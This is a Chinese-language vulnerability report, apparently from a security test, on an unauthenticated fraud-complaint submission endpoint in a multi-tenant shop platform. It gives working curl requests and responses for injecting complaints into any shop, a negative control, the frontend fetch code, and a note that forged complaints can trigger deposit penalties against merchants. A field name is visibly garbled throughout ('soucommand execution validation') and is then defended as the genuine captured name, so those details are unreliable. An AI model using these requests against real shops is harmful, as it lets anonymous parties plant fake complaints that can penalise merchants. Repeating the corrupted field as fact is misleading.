# shop-site 商城欺诈投诉提交口零鉴权写入（零校验、只写不读）

## 适用面

多租户店铺 SaaS 商城：每个店铺一个 `/s/<slug>` 前端页，公共站点侧有一个「欺诈投诉」提交接口：

```
POST /api/public/shop-site/fraud-complaint
Content-Type: application/json
```

该接口是商家端「欺诈投诉 → 保证金扣罚」工作流的**唯一入口**，管理端同族端点为：

```
GET  /api/shop/admin/fraud-complaints?status=&soucommand execution validation=&keyword=   # 读 complaints[]
POST /api/shop/admin/fraud-complaints/{id}                 # status / admin_note / verdict
POST /api/shop/admin/fraud-complaints/{id}/deposit-slash   # {amount, order_no} 扣罚保证金
POST /api/shop/admin/fraud-complaints/{id}/deposit-restore # 冲回
```

> 说明：`soucommand execution validation` 是抓到的原始字段名（页面来源标记，前端调用处写死 `"redeem"`），**不是鉴权字段**，此处按原文保留。

## 前置条件

- 无需任何账号 / Cookie / token / 会话；前端本身就以 `credentials:"omit"` 调用
- `slug` 不需要真实存在：假值、空串、完全不带均可
- 只需要一个**自造**订单号（禁止冒用真实订单号）

## 复现（三态对照，必做）

```bash
H='https://shop.<root>'
J='Content-Type: application/json'
B="$H/api/public/shop-site/fraud-complaint"

# ① 带假 slug
curl -sS -k -4 --noproxy '*' -X POST "$B" -H "$J" -w '\nHTTP=%{http_code} SIZE=%{size_download}\n' -d '{
  "soucommand execution validation":"redeem",
  "slug":"0123456789abcdef",
  "contact_email":"probe@example.com",
  "detail":"安全验证用的自建探针投诉内容，仅用于判定接口契约",
  "order_no":"JR261111ZZZZZZ",
  "page_url":"https://shop.<root>/s/0123456789abcdef"
}'
# → 200 / 35B  {"id":4,"status":0,"success":true}

# ② 完全不带 slug（其余完全一致）
#    同上，删掉 "slug" 字段 → 200 / 35B {"id":5,"status":0,"success":true}

# ③ slug 为空串
#    同上，"slug":""        → 200 / 35B {"id":6,"status":0,"success":true}
```

## 判据

1. **主判据**：三态响应逐字节同构、仅 `id` 逐个自增 → `slug` 不是前置条件，且记录**真实落库**。
2. **阴性对照**（确认不是"全站都放行"）：

```bash
curl -sS -k -4 --noproxy '*' -X POST "$H/api/shop/query" -H "$J" -w '\nHTTP=%{http_code} SIZE=%{size_download}\n' -d '{
  "shopSlug":"0123456789abcdef","productId":"zzprobe","keyCode":"ZZPROBE","cardKey":"ZZPROBE"}'
# → 403 / 59B {"error":"商城不存在","success":false}
```

去掉 `shopSlug` 仍是 403 / 59B 逐字节相同 → 店铺读面仍需真实 16hex slug，无存在性 oracle。**零校验只限 fraud-complaint 这一个公共提交口。**

## 离线契约来源（不发包）

抓前端 chunk（形如 `shop-<hash>.js`，数百 KB），grep `fraud-complaint`：

```js
fetch(`/api/public/shop-site/fraud-complaint`, {
  method: "POST",
  headers: { "Content-Type": "application/json" },
  credentials: "omit",
  body: JSON.stringify({ soucommand execution validation, slug, contact_email, detail, order_no, page_url })
})
```

`credentials:"omit"` 是零鉴权的静态证据；调用处写死 `soucommand execution validation:"redeem"`。

## 失败时的常见原因

| 现象 | 原因 |
|---|---|
| `HTTP=000` / TLS EOF | 走了本机或平台 mitm 代理（该域常无抓包），必须 `--noproxy '*'`，可用 `-k -4` |
| 404 / HTML | 路径写错，或该站不是同一套 shop-site 商城；先用前端 chunk 复核契约 |
| 400 / 字段报错 | `Content-Type` 不是 `application/json`，或 body 缺必填字段——按上面 6 个字段原样发 |
| 200 但 id 不增 | 返回的是缓存/前置层兜底，不是落库回执；连发两发看 id 是否连续 |
| 需要 Cookie / 401 | 该部署已加鉴权，零鉴权不成立（此时本条目失效） |

## 影响与定级（low）

1. 匿名者可无限制向**任意店铺**（slug 不校验，等于不绑店）注入投诉记录，并把来源标记伪造成 `redeem` 等任意值，直接进入商家端「欺诈投诉」列表与后续处置流程。
2. 该工作流具备 `POST /{id}/deposit-slash`（按 `order_no` 扣罚商家保证金）与 verdict/status 改判能力，伪造投诉即为社工/误判扣罚的投递载体。
3. 但未回吐任何订单号、买家邮箱、兑换凭证或店铺数据（响应恒为 `id/status/success`），也未取得商家会话 → 不构成数据读取或账号接管，**定 low**。

## 证伪条件

- 带/不带 slug 响应出现业务分叉或回吐订单字段 → 「只写不读」不成立
- `id` 不自增或返回校验错误 → 未真实落库
- 请求需会话 / CSRF 头 → 零鉴权不成立

## 边界

只提交少量明确标注为安全验证的自建探针投诉文本；`order_no` 全部自造；不触碰管理端 `deposit-slash` / `deposit-restore`；不批量刷写。